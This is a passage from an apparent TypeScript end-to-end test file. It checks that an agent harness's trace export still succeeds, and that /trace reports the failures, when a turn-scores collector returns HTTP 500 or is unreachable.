  expect(fetches.some(f => f.url === 'https://otel.example.com:4318/v1/traces')).toBe(true)
  expect(fetches.filter(f => f.url.includes('/scores'))).toHaveLength(0)
  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('1 exported')
  expect(diag.text).not.toContain('Turn scores')
})

test('E2E turn scores: a posting the collector refuses (HTTP 500) never fails the export, and the failure shows in /trace', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, { scoreStatus: 500 })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'REFUSED_SCORES_PROMPT post the scores anyway', turnId: 'score-t2' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  // The trace exported regardless: the export counter is whole, the scores did not land.
  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('1 exported, 0 export failed')
  expect(diag.text).toContain('0 posted, 3 failed')
  const scores = fetches.filter(f => f.url === 'https://lf.example.com/api/public/scores')
  expect(scores).toHaveLength(3)
})

test('E2E turn scores: an unreachable collector (fetch errors) never fails the export, and the failure shows in /trace', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, { scoreThrows: () => true })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'UNREACHABLE_PROMPT the scores API is down', turnId: 'score-t3' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('1 exported, 0 export failed')
  expect(diag.text).toContain('0 posted, 3 failed')
  expect(fetches.filter(f => f.url === 'https://lf.example.com/api/public/scores')).toHaveLength(3)
})
